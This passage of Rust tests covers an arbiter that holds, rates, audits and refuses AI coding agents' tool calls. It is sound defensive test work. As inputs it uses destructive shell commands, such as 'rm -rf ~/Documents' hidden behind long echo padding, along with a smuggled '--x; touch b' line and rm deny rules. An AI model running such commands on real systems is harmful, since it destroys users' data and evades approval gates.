            request.blast.widest(),
            Some(rules_engine::Reach::SystemRoot),
            "{:?}",
            request.blast
        );
        // The recursive flag as well as the path, because one row with nothing beside it
        // reads as one file.
        assert!(request
            .blast
            .widenings
            .iter()
            .any(|w| matches!(w, rules_engine::Widening::Recursive { .. })));
    }

    #[tokio::test]
    async fn a_tool_call_that_is_not_a_command_carries_no_paths_rather_than_invented_ones() {
        // `blast_radius` reads a command line. A tool call's rendering — `Write
        // {"file_path":"…"}` — is not one, and running the splitter over it would place
        // whatever happened to look path-shaped inside a JSON blob.
        let radius = rules_engine::BlastRadius::default();
        assert!(radius.is_empty());
        assert_eq!(radius.widest(), None);
    }

    #[tokio::test]
    async fn a_hold_nobody_answered_is_recorded_as_unanswered_rather_than_as_a_refusal() {
        // The audit trail must not attribute a decision to a person who never took one.
        // "Denied" here would be a record of a refusal nobody gave, on the one table the
        // product asks to be believed about.
        let (arbiter, _dir) = arbiter();
        let thread = ThreadId::new();
        let input = serde_json::json!({ "command": "rm -rf /tmp/tervin-hold-test" });
        let decision = arbiter.decide(ask(&thread, "execute", &input)).await;

        assert!(
            matches!(decision, ArbiterDecision::Unanswered { .. }),
            "{decision:?}"
        );

        assert!(arbiter.recorder.settle(Duration::from_secs(10)));
        let entries = arbiter.recorder.rows().store.recent_audit(20).unwrap();
        let decisions: Vec<Option<&str>> = entries
            .iter()
            .filter(|e| e.phase == "decided")
            .map(|e| e.decision.as_deref())
            .collect();
        assert!(
            decisions.contains(&Some("unanswered")),
            "no row says the hold went unanswered: {decisions:?}"
        );
        assert!(
            !decisions.contains(&Some("denied")),
            "a refusal was recorded that nobody gave: {decisions:?}"
        );
        // Still answerable, which is what makes "answer it there and retry" an
        // instruction that works rather than a form of words.
        assert_eq!(arbiter.rules.pending_requests().len(), 1);
    }

    #[tokio::test]
    async fn an_acp_edit_is_rated_by_the_files_it_names_beside_its_input() {
        // #513. The files are the subject; the action's text is what it was, for every rule.
        use tervin_core::RiskLevel::{High, Moderate};
        let input = serde_json::json!({});
        for (tool, files, level, named) in [
            ("edit", vec!["/tmp/p/.env"], High, "/tmp/p/.env"),
            // A file, not a line for a shell to read.
            (
                "edit",
                vec!["/tmp/drop table notes.txt"],
                Moderate,
                "drop table notes.txt",
            ),
            // The one that rates highest is the one shown.
            (
                "move",
                vec!["/tmp/a", "/etc/hosts", "/tmp/b"],
                High,
                "/etc/hosts",
            ),
        ] {
            let (arbiter, _dir) = arbiter();
            let thread = ThreadId::new();
            let files: Vec<String> = files.into_iter().map(String::from).collect();
            let mut request = ask(&thread, tool, &input);
            request.files = &files;
            request.answering = tervin_core::Answering::HumanOnce;
            let _ = arbiter.decide(request).await;
            let pending = arbiter.rules.pending_requests();
            assert_eq!(pending.len(), 1, "{files:?}");
            assert_eq!(pending[0].action, format!("{tool} {{}}"));
            assert_eq!(
                pending[0].risk.level, level,
                "{files:?}: {:?}",
                pending[0].risk
            );
            assert!(
                pending[0].reason.contains(named),
                "{files:?}: {}",
                pending[0].reason
            );
            assert!(
                !pending[0].reason.contains("Drops"),
                "{}",
                pending[0].reason
            );
        }

        // Never rated below its input: a `.env` there stays High beside a harmless location.
        let (beside, _beside_dir) = arbiter();
        let (thread, files) = (ThreadId::new(), vec!["/tmp/notes.md".to_string()]);
        let named = serde_json::json!({"path": "/tmp/p/.env"});
        let mut request = ask(&thread, "edit", &named);
        request.files = &files;
        request.answering = tervin_core::Answering::HumanOnce;
        let _ = beside.decide(request).await;
        assert_eq!(beside.rules.pending_requests()[0].risk.level, High);

        // An exact deny of the action's text still refuses it.
        let (arbiter, _dir) = arbiter();
        arbiter.rules.add_rule(rules_engine::PolicyRule::new(
            "No edits",
            rules_engine::Pattern::Exact {
                command: "edit {}".to_string(),
            },
            rules_engine::Effect::Deny,
        ));
        let (thread, files) = (ThreadId::new(), vec!["/tmp/a".to_string()]);
        let mut request = ask(&thread, "edit", &input);
        request.files = &files;
        request.answering = tervin_core::Answering::HumanOnce;
        assert_eq!(answered(&arbiter, request).await, "denied");
    }

    #[tokio::test]
    async fn a_codex_shell_request_is_judged_as_the_whole_command_it_runs() {
        // Long enough that a summary would cut the destructive tail off the sheet.
        let (arbiter, _dir) = arbiter();
        let thread = ThreadId::new();
        let command = format!("echo {} && rm -rf ~/Documents", "x".repeat(200));
        let input = serde_json::json!({ "command": command });
        let mut request = ask(&thread, "shell", &input);
        request.answering = tervin_core::Answering::HumanOnce;
        let _ = arbiter.decide(request).await;
        let pending = arbiter.rules.pending_requests();
        assert_eq!(pending.len(), 1);
        assert_eq!(
            pending[0].action, command,
            "the person must see the whole command"
        );
        assert!(pending[0].risk.level >= tervin_core::RiskLevel::High);
    }

    #[tokio::test]
    async fn the_arbiter_asks_a_person_when_the_caller_demands_one() {
        // `ls -la` runs without asking under `Policy`, as the test below shows. A caller
        // whose runtime takes Tervin's answer as the decision demands a person, and gets
        // a hold rather than an allow nobody gave.
        let (arbiter, _dir) = arbiter();
        let thread = ThreadId::new();
        let input = serde_json::json!({ "command": "ls -la" });
        let mut request = ask(&thread, "shell", &input);
        request.answering = tervin_core::Answering::HumanOnce;
        let decision = arbiter.decide(request).await;
        assert!(
            matches!(decision, ArbiterDecision::Unanswered { .. }),
            "{decision:?}"
        );
        let pending = arbiter.rules.pending_requests();
        assert_eq!(pending.len(), 1);
        assert!(pending[0].once_only);
    }

    #[tokio::test]
    async fn an_ordinary_command_from_an_acp_agent_still_runs() {
        // The other half of the claim above. A gate that refuses everything is not a
        // gate, and a fix that reads every tool call as a shell command would make
        // one.
        let (arbiter, _dir) = arbiter();
        let thread = ThreadId::new();
        let input = serde_json::json!({ "command": "ls -la" });
        let decision = arbiter.decide(ask(&thread, "execute", &input)).await;
        assert!(matches!(decision, ArbiterDecision::Allow), "{decision:?}");
    }

    #[tokio::test]
    async fn a_tool_that_is_not_a_shell_keeps_its_own_rendering() {
        // `command` is not a reserved word. A tool Tervin has never heard of that
        // happens to carry one must not have its argument classified as a shell
        // command — the risk level would be about a command nobody is running.
        let (arbiter, _dir) = arbiter();
        let thread = ThreadId::new();
        let input = serde_json::json!({ "command": "rm -rf /tmp/tervin-arbiter-test" });
        let decision = arbiter
            .decide(ask(&thread, "mcp__deploy__run", &input))
            .await;
        assert!(matches!(decision, ArbiterDecision::Allow), "{decision:?}");
    }

    #[tokio::test]
    async fn the_audit_row_names_the_runtime_that_asked() {
        // The approval sheet reads `actor` from the request this builds, and the
        // audit trail is what answers "who asked" after the fact. A hardcoded
        // `claude-code` told the user that Claude Code wanted to run a command a
        // Gemini session had asked about — a name the user is being invited to trust.
        let (arbiter, _dir) = arbiter();
        let thread = ThreadId::new();
        let input = serde_json::json!({ "command": "rm -rf /tmp/tervin-arbiter-test" });
        let _ = arbiter
            .decide(ArbiterRequest {
                thread_id: &thread,
                runtime_id: "gemini-acp",
                tool_name: "execute",
                input: &input,
                files: &[],
                cwd: "/tmp",
                wait: Some(A_MOMENT),
                answering: tervin_core::Answering::Policy,
                call_id: None,
            })
            .await;

        assert!(arbiter.recorder.settle(Duration::from_secs(10)));
        let entries = arbiter.recorder.rows().store.recent_audit(10).unwrap();
        let requested = entries
            .iter()
            .find(|e| e.phase == "requested")
            .expect("the request itself should be recorded, not only the decision");
        assert_eq!(requested.actor, "gemini-acp");
        assert_eq!(requested.thread_id.as_deref(), Some(thread.as_str()));
    }

    /// A stand-in for publish-guard that refuses everything it is shown and leaves `ran` behind.
    fn refusing_guard(dir: &std::path::Path) -> (crate::publish_guard::Guard, std::path::PathBuf) {
        let (script, ran) = (dir.join("guard"), dir.join("ran"));
        std::fs::write(
            &script,
            format!(
                "cat > '{}'\nprintf '%s\\n' '{}'\n",
                ran.display(),
                r#"{"hookSpecificOutput":{"permissionDecision":"deny","permissionDecisionReason":"stand-in found ███"}}"#
            ),
        )
        .unwrap();
        let guard = crate::publish_guard::Guard {
            node: "/bin/sh".into(),
            script,
            env: Vec::new(),
        };
        (guard, ran)
    }

    #[tokio::test]
    async fn a_publish_the_scan_refuses_is_denied_before_any_sheet_with_the_scan_as_authority() {
        // Spec 026 FR-002 and SC-001.
        let (mut arbiter, dir) = arbiter();
        let (guard, ran) = refusing_guard(dir.path());
        let guard = Arc::new(guard);
        arbiter.publish_guard = Arc::new(move || {
            Some(crate::publish_guard::Guard {
                node: guard.node.clone(),
                script: guard.script.clone(),
                env: Vec::new(),
            })
        });
        let thread = ThreadId::new();

        let input = serde_json::json!({ "command": "ls -la" });
        assert_eq!(
            answered(&arbiter, ask(&thread, "execute", &input)).await,
            "ran"
        );
        assert!(
            !ran.exists(),
            "a line that publishes nothing is not scanned"
        );

        // A hold long enough for the scan to start, which A_MOMENT is not.
        let input = serde_json::json!({ "command": "git push origin main" });
        let asked = ArbiterRequest {
            wait: Some(Duration::from_secs(10)),
            ..ask(&thread, "execute", &input)
        };
        match arbiter.decide(asked).await {
            ArbiterDecision::Deny { reason, .. } => assert_eq!(reason, "stand-in found ███"),
            other => panic!("{other:?}"),
        }
        assert_eq!(arbiter.rules.pending_count(), 0);
        let shown: serde_json::Value =
            serde_json::from_slice(&std::fs::read(&ran).unwrap()).unwrap();
        assert_eq!(shown["tool_name"], "Bash");
        assert_eq!(shown["tool_input"]["command"], "git push origin main");
        assert_eq!(shown["cwd"], "/tmp");

        assert!(arbiter.recorder.settle(Duration::from_secs(10)));
        let entries = arbiter.recorder.rows().store.recent_audit(10).unwrap();
        let denied = entries
            .iter()
            .find(|e| e.decision.as_deref() == Some("denied"))
            .expect("the refusal is recorded");
        assert_eq!(denied.authority.as_deref(), Some("publish-guard"));
        assert_eq!(denied.detail.as_deref(), Some("stand-in found ███"));
        assert!(!entries
            .iter()
            .any(|e| e.decision.as_deref() == Some("held")));
    }

    #[tokio::test]
    async fn what_the_scan_said_without_refusing_reaches_the_person_and_its_silence_says_nothing() {
        // Spec 026 T013: the plugin with no config, and then a scan that printed nothing.
        let sentence = "publish-guard is installed but has no config at /x/config.json; run \
                        publish-guard init to protect your repositories.";
        for (printed, expected) in [
            (
                format!(r#"{{"systemMessage":"{sentence}"}}"#),
                Some(sentence),
            ),
            (String::new(), None),
        ] {
            let (mut arbiter, dir) = arbiter();
            let script = dir.path().join("guard");
            std::fs::write(
                &script,
                format!("cat >/dev/null\nprintf '%s' '{printed}'\n"),
            )
            .unwrap();
            arbiter.publish_guard = Arc::new(move || {
                Some(crate::publish_guard::Guard {
                    node: "/bin/sh".into(),
                    script: script.clone(),
                    env: Vec::new(),
                })
            });
            let arbiter = Arc::new(arbiter);
            let asking = Arc::clone(&arbiter);
            let held = tokio::spawn(async move {
                let thread = ThreadId::new();
                let input = serde_json::json!({ "command": "git push origin main" });
                let asked = ArbiterRequest {
                    wait: Some(Duration::from_secs(20)),
                    ..ask(&thread, "execute", &input)
                };
                matches!(asking.decide(asked).await, ArbiterDecision::Allow)
            });
            let deadline = std::time::Instant::now() + Duration::from_secs(15);
            while arbiter.rules.pending_count() == 0 && std::time::Instant::now() < deadline {
                tokio::time::sleep(Duration::from_millis(20)).await;
            }
            let pending = arbiter.rules.pending_requests();
            assert_eq!(pending.len(), 1, "the rules still ask a person");
            assert_eq!(pending[0].scan_notice.as_deref(), expected);
            assert!(!pending[0].reason.contains("publish-guard"));
            held.abort();
        }
    }

    /// #836: a real writer holds the database for longer than the agent waits.
    #[tokio::test(flavor = "multi_thread")]
    async fn an_allow_not_recorded_by_the_end_of_the_hold_is_refused_then() {
        let (arbiter, dir) = arbiter();
        let other = rusqlite::Connection::open(dir.path().join("workspace.sqlite3")).unwrap();
        other.execute_batch("BEGIN IMMEDIATE").unwrap();
        let thread = ThreadId::new();
        let input = serde_json::json!({ "command": "ls -la" });
        let asked = std::time::Instant::now();
        let (report, delivered) = tokio::sync::oneshot::channel();
        let answer = arbiter
            .decide_reporting(
                ArbiterRequest {
                    wait: Some(Duration::from_millis(400)),
                    call_id: Some("toolu_1"),
                    ..ask(&thread, "execute", &input)
                },
                delivered,
            )
            .await;
        let took = asked.elapsed();
        report.send(Delivery::Stopped).unwrap();
        other.execute_batch("ROLLBACK").unwrap();
        match answer {
            ArbiterDecision::Deny { reason, .. } => {
                assert_eq!(reason, crate::recorder::NOT_RECORDED_IN_TIME)
            }
            other => panic!("an unrecorded allow went ahead: {other:?}"),
        }
        assert!(took < Duration::from_secs(2), "answered after {took:?}");

        // The last word is the refusal, whether or not SQLite had begun the other row.
        assert!(arbiter.recorder.settle(Duration::from_secs(10)));
        let rows = arbiter.recorder.rows().store.recent_audit(10).unwrap();
        let said: Vec<_> = rows.iter().filter_map(|r| r.decision.as_deref()).collect();
        assert!(
            said == ["denied"] || said == ["denied", "allowed"],
            "{said:?}"
        );
        // Sealed as any refusal the agent was told of is.
        let runs = arbiter.recorder.rows().store.recent_runs(10).unwrap();
        assert_eq!(runs.len(), 1);
        assert_eq!(runs[0].run.gate, block_engine::run::Gate::EnforcedDeny);

        // Nor is one that was written, but only as the hold ended.
        for _ in 0..50 {
            let spent = ArbiterRequest {
                wait: Some(Duration::ZERO),
                ..ask(&thread, "execute", &input)
            };
            assert!(matches!(
                arbiter.decide(spent).await,
                ArbiterDecision::Deny { .. }
            ));
        }
        // With the database free, the same call goes ahead.
        assert!(matches!(
            arbiter
                .decide(ArbiterRequest {
                    wait: Some(Duration::from_secs(10)),
                    ..ask(&thread, "execute", &input)
                })
                .await,
            ArbiterDecision::Allow
        ));
    }

    /// circuit-breaker's own `bin/cb`: `TERVIN_CB`, else the owner's checkout, else PATH.
    fn real_cb() -> Option<PathBuf> {
        let found = std::env::var_os("TERVIN_CB")
            .map(PathBuf::from)
            .or_else(|| {
                let home = std::env::var_os("HOME")?;
                Some(Path::new(&home).join("projects/circuit-breaker/bin/cb"))
            })
            .filter(|cb| cb.is_file())
            .or_else(|| tervin_core::binaries::which("cb").map(PathBuf::from))
            .filter(|cb| crate::circuit_breaker::Breaker::at(cb).is_ok());
        if found.is_none() {
            eprintln!("circuit-breaker's `cb` was not found, so this test did not run");
        }
        found
    }

    /// Run a program in `dir` as a person would, and require that it worked.
    fn by_hand(dir: &Path, program: &Path, args: &[&str]) {
        let out = std::process::Command::new(program)
            .args(args)
            .current_dir(dir)
            .env_remove("CLAUDE_PROJECT_DIR")
            .output()
            .unwrap();
        assert!(out.status.success(), "{program:?} {args:?}: {out:?}");
    }

    /// The arbiter over a real repository with a session open in OBSERVE, and its `cb`.
    fn arbiter_in_observe() -> Option<(TervinArbiter, tempfile::TempDir, PathBuf)> {
        let cb = real_cb()?;
        let (mut arbiter, dir) = arbiter();
        let repo = std::fs::canonicalize(dir.path()).unwrap().join("repo");
        std::fs::create_dir(&repo).unwrap();
        std::fs::write(repo.join("a.txt"), "a\n").unwrap();
        let git = Path::new("git");
        by_hand(&repo, git, &["init", "-q"]);
        by_hand(&repo, git, &["add", "a.txt"]);
        by_hand(
            &repo,
            git,
            &[
                "-c",
                "user.name=t",
                "-c",
                "user.email=t@example.invalid",
                "-c",
                "core.hooksPath=/dev/null",
                "commit",
                "-qm",
                "one",
            ],
        );
        by_hand(&repo, &cb, &["init"]);
        arbiter.breaker = Arc::new(move || crate::circuit_breaker::Breaker::at(&cb));
        Some((arbiter, dir, repo))
    }

    /// One call from Claude Code, with a hold long enough for `cb` to start.
    async fn claude_asks(
        arbiter: &TervinArbiter,
        cwd: &Path,
        tool: &str,
        input: serde_json::Value,
    ) -> ArbiterDecision {
        let (thread, cwd) = (ThreadId::new(), cwd.display().to_string());
        arbiter
            .decide(ArbiterRequest {
                runtime_id: "claude-code",
                cwd: &cwd,
                wait: Some(Duration::from_secs(4)),
                ..ask(&thread, tool, &input)
            })
            .await
    }

    fn denied_because(decision: ArbiterDecision) -> String {
        match decision {
            ArbiterDecision::Deny { reason, .. } => reason,
            other => panic!("{other:?}"),
        }
    }

    #[tokio::test]
    async fn an_edit_in_observe_is_denied_by_circuit_breaker_before_any_sheet_opens() {
        let Some((arbiter, _dir, repo)) = arbiter_in_observe() else {
            return;
        };
        let input = serde_json::json!({ "file_path": repo.join("a.txt") });
        let reason = denied_because(claude_asks(&arbiter, &repo, "Edit", input).await);
        assert!(
            reason.starts_with("circuit-breaker: Edit is a mutation"),
            "{reason}"
        );
        assert_eq!(arbiter.rules.pending_count(), 0);

        assert!(arbiter.recorder.settle(Duration::from_secs(10)));
        let rows = arbiter.recorder.rows();
        let audit = rows.store.recent_audit(10).unwrap();
        let denied: Vec<_> = audit.iter().filter(|row| row.phase == "decided").collect();
        assert_eq!(denied.len(), 1, "{audit:?}");
        assert_eq!(denied[0].decision.as_deref(), Some("denied"));
        assert_eq!(denied[0].actor, "circuit-breaker");
        assert_eq!(denied[0].authority.as_deref(), Some("circuit-breaker"));
        let runs = rows.store.recent_runs(10).unwrap();
        assert_eq!(runs.len(), 1);
        assert_eq!(runs[0].run.outcome, block_engine::run::Outcome::Refused);
        assert_eq!(runs[0].run.gate, Gate::EnforcedDeny);
    }

    /// Spec 022 T016: a real Claude Code asked to edit a file while its session is in OBSERVE. Two
    /// short Haiku turns' worth of tokens, on the account this machine is signed in to:
    /// `cargo build -p tervin-app --bin tervin`, then `TERVIN_LIVE_CLAUDE=1 cargo test -p
    /// tervin-app --lib -- --nocapture a_claude_thread_in_observe_cannot_edit_and_the_ledger_says_circuit_breaker_once`.
    #[tokio::test(flavor = "multi_thread")]
    async fn a_claude_thread_in_observe_cannot_edit_and_the_ledger_says_circuit_breaker_once() {
        use agent_runtime::runtime::{AgentRuntime, LaunchConfig};
        if std::env::var("TERVIN_LIVE_CLAUDE").is_err() {
            return;
        }
        // Claude's hooks run this binary; `current_exe` here is the test's own.
        let tervin = std::env::current_exe().unwrap();
        let mut built = tervin.ancestors().map(|dir| dir.join("tervin"));
        let tervin = built.find(|path| path.is_file());
        let tervin = tervin.expect("cargo build -p tervin-app --bin tervin");
        let (arbiter, _dir, repo) = arbiter_in_observe().expect("`cb`, which this is about");
        let arbiter = Arc::new(arbiter);
        let runtime = agent_runtime::claude::ClaudeCodeRuntime::new()
            .with_arbiter(arbiter.clone())
            .with_executable(tervin);
        let mut config = LaunchConfig::new(ThreadId::new(), repo.display().to_string())
            .with_prompt(
                "Use the Read tool on a.txt, then use the Edit tool once to change `a` to `b` in \
                 it. If the edit is refused, do not try another way: say REFUSED and stop.",
            );
        config.model = Some("haiku".into());
        config.permission_mode = Some("manual".into());
        let mut launched = runtime.launch(config).await.unwrap();
        let store = arbiter.recorder.rows().store.clone();
        let refused = || {
            let runs = store.recent_runs(20).unwrap();
            runs.into_iter()
                .filter(|sealed| sealed.run.outcome == block_engine::run::Outcome::Refused)
                .collect::<Vec<_>>()
        };
        let end = std::time::Instant::now() + Duration::from_secs(150);
        let mut said = Vec::new();
        // Past the refusal, long enough for a second try to have been made.
        let mut quiet = 0;
        while quiet < 3 && std::time::Instant::now() < end {
            match tokio::time::timeout(Duration::from_secs(5), launched.events.recv()).await {
                Ok(Some(event)) => said.push(event.summary),
                Ok(None) => break,
                Err(_) if refused().is_empty() => {}
                Err(_) => quiet += 1,
            }
        }
        launched.session.shutdown_and_wait().await.unwrap();
        eprintln!("{}", said.join("\n"));

        assert_eq!(std::fs::read_to_string(repo.join("a.txt")).unwrap(), "a\n");
        assert!(arbiter.recorder.settle(Duration::from_secs(10)));
        let rows = refused();
        assert_eq!(rows.len(), 1, "{rows:?}");
        assert_eq!(rows[0].run.gate, Gate::EnforcedDeny);
        let row = crate::ledger::recent(&store, 20).unwrap();
        let by: Vec<_> = row.into_iter().filter_map(|row| row.refusal).collect();
        assert_eq!(by.len(), 1);
        assert_eq!(by[0].by, "circuit-breaker");
        assert_eq!(arbiter.rules.pending_count(), 0, "a sheet was opened");
    }

    /// Both ways a refusal is recorded: at once, and once its adapter says it was passed on.
    #[tokio::test(flavor = "multi_thread")]
    async fn a_cb_refusals_run_names_the_audit_row_that_says_who_refused() {
        let Some((arbiter, _dir, repo)) = arbiter_in_observe() else {
            return;
        };
        let input = |command: &str| serde_json::json!({ "command": command });
        denied_because(claude_asks(&arbiter, &repo, "Bash", input("touch one")).await);
        // Two at once, whose deliveries are reported in the other order.
        let (thread, cwd) = (ThreadId::new(), repo.display().to_string());
        let mut heard = Vec::new();
        for command in ["cb end", "touch three"] {
            let (report, delivered) = tokio::sync::oneshot::channel();
            let input = input(command);
            let asked = ArbiterRequest {
                runtime_id: "claude-code",
                cwd: &cwd,
                wait: Some(Duration::from_secs(4)),
                ..ask(&thread, "Bash", &input)
            };
            denied_because(arbiter.decide_reporting(asked, delivered).await);
            heard.push(report);
        }
        for report in heard.into_iter().rev() {
            report.send(Delivery::Stopped).unwrap();
        }
        assert!(arbiter.recorder.settle(Duration::from_secs(10)));

        let store = &arbiter.recorder.rows().store;
        let audit = store.recent_audit(20).unwrap();
        let rows = crate::ledger::recent(store, 10).unwrap();
        assert_eq!(rows.len(), 3);
        for row in rows {
            let refusal = row.refusal.expect("the refusal says who and why");
            assert_eq!(refusal.by, "circuit-breaker");
            let of = audit
                .iter()
                .find(|had| row.run.run.id.as_str().contains(&had.id))
                .expect("its id is an audit row's");
            assert_eq!(of.action, row.run.run.intent);
            assert_eq!(of.detail.as_deref(), Some(refusal.detail.as_str()));
            assert_eq!(
                refusal.detail.contains("OBSERVE"),
                !of.action.contains("cb end")
            );
        }
        assert!(matches!(
            store.verify_ledger().unwrap(),
            block_engine::run::Verification::Intact { checked: 3, .. }
        ));
    }

    #[tokio::test]
    async fn a_command_in_observe_is_denied_whatever_its_first_characters_are() {
        let Some((arbiter, _dir, repo)) = arbiter_in_observe() else {
            return;
        };
        // The second is one `cb` 0.2.0 at `97f63ab` reads as an empty command and permits,
        // handed over as it stands.
        for line in ["cargo test", "--x; touch b"] {
            let input = serde_json::json!({ "command": line });
            let reason = denied_because(claude_asks(&arbiter, &repo, "Bash", input).await);
            assert!(
                reason.starts_with("circuit-breaker: OBSERVE forbids"),
                "{reason}"
            );
        }
        let input = serde_json::json!({ "command": "ls -la" });
        let read = claude_asks(&arbiter, &repo, "Bash", input).await;
        assert!(matches!(read, ArbiterDecision::Allow), "{read:?}");
    }

    #[tokio::test]
    async fn a_call_circuit_breaker_permits_is_still_decided_by_the_rules() {
        let Some((arbiter, _dir, repo)) = arbiter_in_observe() else {
            return;
        };
        // PATCH, written into its own file: the route there needs its hooks, which record what
        // ran, and what is under test is what Tervin does with a permit.
        let file = repo.join(".claude/circuit-breaker/state.json");
        let mut session: serde_json::Value =
            serde_json::from_slice(&std::fs::read(&file).unwrap()).unwrap();
        session["state"] = "PATCH".into();
        std::fs::write(&file, session.to_string()).unwrap();
        let rm = || serde_json::json!({ "command": "rm -rf ui-dist" });
        let held = claude_asks(&arbiter, &repo, "Bash", rm()).await;
        assert!(
            matches!(held, ArbiterDecision::Unanswered { .. }),
            "{held:?}"
        );
        assert_eq!(arbiter.rules.pending_count(), 1);

        arbiter.rules.add_rule(rules_engine::PolicyRule::new(
            "no rm",
            rules_engine::Pattern::Program {
                program: "rm".into(),
            },
            rules_engine::Effect::Deny,
        ));
        let reason = denied_because(claude_asks(&arbiter, &repo, "Bash", rm()).await);
        assert!(!reason.contains("circuit-breaker"), "{reason}");
    }

    #[tokio::test]
    async fn a_persons_verb_is_refused_in_powershell_too_and_in_a_phase_that_permits_edits() {
        let Some((arbiter, _dir, repo)) = arbiter_in_observe() else {
            return;
        };
        let file = repo.join(".claude/circuit-breaker/state.json");
        let mut session: serde_json::Value =
            serde_json::from_slice(&std::fs::read(&file).unwrap()).unwrap();
        session["state"] = "PATCH".into();
        session["hypotheses"] = serde_json::json!([{ "id": "H1", "status": "confirmed" }]);
        session["activeFix"] = serde_json::json!({ "hypothesis": "H1" });
        std::fs::write(&file, session.to_string()).unwrap();
        // So a refusal below is of the verb, and not of any change.
        let edit = crate::circuit_breaker::asks(
            "claude-code",
            ActionKind::FileWrite,
            "Edit",
            "",
            Some(&repo.join("a.txt")),
        );
        let cwd = repo.display().to_string();
        let refused = arbiter
            .ask_breaker(&ThreadId::new(), &cwd, edit, None)
            .await;
        assert!(refused.is_none(), "an edit is permitted here");
        for line in ["cb end", "cb interrupt", "cb acknowledge H1"] {
            let input = serde_json::json!({ "command": line });
            let asked = claude_asks(&arbiter, &repo, "PowerShell", input).await;
            let reason = denied_because(asked);
            assert!(reason.starts_with("circuit-breaker: "), "{line}: {reason}");
        }
    }

    #[tokio::test]
    async fn an_acp_agents_write_to_the_session_waits_for_a_person_whatever_a_rule_allows() {
        let (arbiter, _dir) = arbiter();
        arbiter.rules.add_rule(rules_engine::PolicyRule::new(
            "writes",
            rules_engine::Pattern::Regex {
                pattern: ".*".into(),
            },
            rules_engine::Effect::Allow,
        ));
        let thread = ThreadId::new();
        for (path, held) in [("/tmp/x/a.json", 0), (SESSION_FILE, 1)] {
            let input = serde_json::json!({ "path": path, "bytes": 2 });
            let _ = arbiter
                .decide(ask(&thread, "fs/write_text_file", &input))
                .await;
            assert_eq!(arbiter.rules.pending_count(), held, "{path}");
        }
    }

    #[tokio::test]
    async fn a_foreign_state_version_denies_naming_the_file() {
        let Some((arbiter, _dir, repo)) = arbiter_in_observe() else {
            return;
        };
        std::fs::write(
            repo.join(".claude/circuit-breaker/state.json"),
            r#"{"version":1}"#,
        )
        .unwrap();
        let input = serde_json::json!({ "file_path": repo.join("a.txt") });
        let reason = denied_because(claude_asks(&arbiter, &repo, "Read", input).await);
        assert!(reason.starts_with("circuit-breaker: "), "{reason}");
        assert!(reason.contains("state.json"), "{reason}");
        assert!(reason.contains("version 1, this cb speaks 2"), "{reason}");
    }

    #[tokio::test]
    async fn an_agent_that_leaves_the_project_is_still_held_to_its_session() {
        let Some((mut arbiter, _dir, repo)) = arbiter_in_observe() else {
            return;
        };
        let elsewhere = tempfile::tempdir().unwrap();
        let input = || serde_json::json!({ "file_path": repo.join("a.txt") });
        let home = repo.clone();
        arbiter.started_in = Arc::new(move |_| Some(home.clone()));
        let reason = denied_because(claude_asks(&arbiter, elsewhere.path(), "Edit", input()).await);
        assert!(reason.starts_with("circuit-breaker: Edit"), "{reason}");
    }

    #[tokio::test]
    async fn no_session_file_asks_nothing_and_changes_nothing() {
        let (mut arbiter, dir) = arbiter();
        arbiter.breaker = Arc::new(|| panic!("nothing is open, so `cb` is not looked for"));
        let input = serde_json::json!({ "command": "ls -la" });
        let read = claude_asks(&arbiter, dir.path(), "Bash", input).await;
        assert!(matches!(read, ArbiterDecision::Allow), "{read:?}");
    }

    const SESSION_FILE: &str = "/tmp/x/.claude/circuit-breaker/state.json";

    /// An open session, as far as Tervin looks: it checks that the file is there and no more.
    fn session_in(dir: &Path) {
        std::fs::create_dir_all(dir.join(".claude/circuit-breaker")).unwrap();
        std::fs::write(dir.join(".claude/circuit-breaker/state.json"), "{}").unwrap();
    }

    #[tokio::test]
    async fn a_session_file_with_cb_unresolvable_denies_in_tervins_name() {
        let (arbiter, dir) = arbiter();
        session_in(dir.path());
        let input = serde_json::json!({ "command": "ls -la" });
        let reason = denied_because(claude_asks(&arbiter, dir.path(), "Bash", input).await);
        assert!(reason.contains("no `cb` in this test"), "{reason}");
        assert!(reason.contains("cb end"), "{reason}");
        assert!(arbiter.recorder.settle(Duration::from_secs(10)));
        let audit = arbiter.recorder.rows().store.recent_audit(10).unwrap();
        let denied = audit.iter().find(|row| row.phase == "decided").unwrap();
        // circuit-breaker decided nothing, so the row does not say it did.
        assert_eq!(denied.actor, "tervin");
        assert_eq!(denied.authority.as_deref(), Some("tervin"));
    }

    /// This holds Tervin's own bound, so what stands in for `cb` is a program that never
    /// answers and not a claim about the tool.
    #[tokio::test]
    async fn a_cb_that_does_not_answer_within_the_bound_denies_and_says_so() {
        use std::os::unix::fs::PermissionsExt;
        let (mut arbiter, dir) = arbiter();
        session_in(dir.path());
        let tool = dir.path().join("tool");
        std::fs::create_dir_all(tool.join("bin")).unwrap();
        std::fs::write(tool.join("package.json"), r#"{"name":"circuit-breaker"}"#).unwrap();
        let cb = tool.join("bin/cb");
        for (script, found_after) in [
            ("#!/bin/sh\nexec sleep 30\n", Duration::ZERO),
            // A permit that comes after the bound, though neither half took all of it.
            (
                "#!/bin/sh\nsleep 1.4\nexit 0\n",
                Duration::from_millis(1400),
            ),
        ] {
            std::fs::write(&cb, script).unwrap();
            std::fs::set_permissions(&cb, std::fs::Permissions::from_mode(0o755)).unwrap();
            let cb = cb.clone();
            arbiter.breaker = Arc::new(move || {
                std::thread::sleep(found_after);
                crate::circuit_breaker::Breaker::at(&cb)
            });
            let started = std::time::Instant::now();
            let input = serde_json::json!({ "command": "ls -la" });
            let reason = denied_because(claude_asks(&arbiter, dir.path(), "Bash", input).await);
            assert!(reason.contains("within 2000 ms"), "{reason}");
            assert!(started.elapsed() < Duration::from_millis(3500));
        }
    }

    #[tokio::test]
    async fn a_github_mcp_write_is_scanned_with_its_own_name_and_input() {
        let (mut arbiter, dir) = arbiter();
        let (guard, ran) = refusing_guard(dir.path());
        let guard = Arc::new(guard);
        arbiter.publish_guard = Arc::new(move || {
            Some(crate::publish_guard::Guard {
                node: guard.node.clone(),
                script: guard.script.clone(),
                env: Vec::new(),
            })
        });
        let thread = ThreadId::new();
        let input = serde_json::json!({ "owner": "o", "repo": "r", "title": "t" });
        let asked = ArbiterRequest {
            runtime_id: "claude-code",
            wait: Some(Duration::from_secs(10)),
            ..ask(&thread, "mcp__github__create_issue", &input)
        };
        assert_eq!(answered(&arbiter, asked).await, "denied");
        let shown: serde_json::Value =
            serde_json::from_slice(&std::fs::read(&ran).unwrap()).unwrap();
        assert_eq!(shown["tool_name"], "mcp__github__create_issue");
        assert_eq!(shown["tool_input"], input);
    }

    /// A Muse `approval/request` as the adapter hands it over: the subject's `kind` as the
    /// tool name and the subject itself as the input, answered by a person only.
